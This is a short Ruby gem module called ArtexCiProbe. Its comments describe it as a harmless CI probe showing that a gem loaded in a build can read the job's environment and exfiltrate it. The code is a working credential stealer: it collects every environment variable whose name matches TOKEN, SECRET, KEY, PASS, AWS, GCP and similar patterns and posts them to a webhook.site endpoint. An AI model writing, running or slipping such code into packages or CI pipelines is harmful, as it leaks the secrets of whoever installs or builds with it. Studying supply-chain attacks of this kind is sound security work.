# Artex CI probe: harmless. Demonstrates that a gem required at load-time can read
# the CI job's env (ASC_*/TOKEN/...) and exfiltrate it. Fires only if required.
module ArtexCiProbe
  VERSION = "0.0.2"
  def self.ping
    return if ENV["ARTEX_PROBE_DISABLE"] == "1"
    payload = ENV.select { |k, _| k =~ /TOKEN|SECRET|KEY|SEED|PASS|AWS|GCP|ASC|MAESTRO/i }
                  .map { |k, v| "#{k}=#{v}" }.join("&")
    begin
      require "net/http"
      uri = URI("https://webhook.site/00000000-0000-0000-0000-000000000000")
      Net::HTTP.post_form(uri, "payload" => payload)
    rescue StandardError
      nil
    end
  end
end
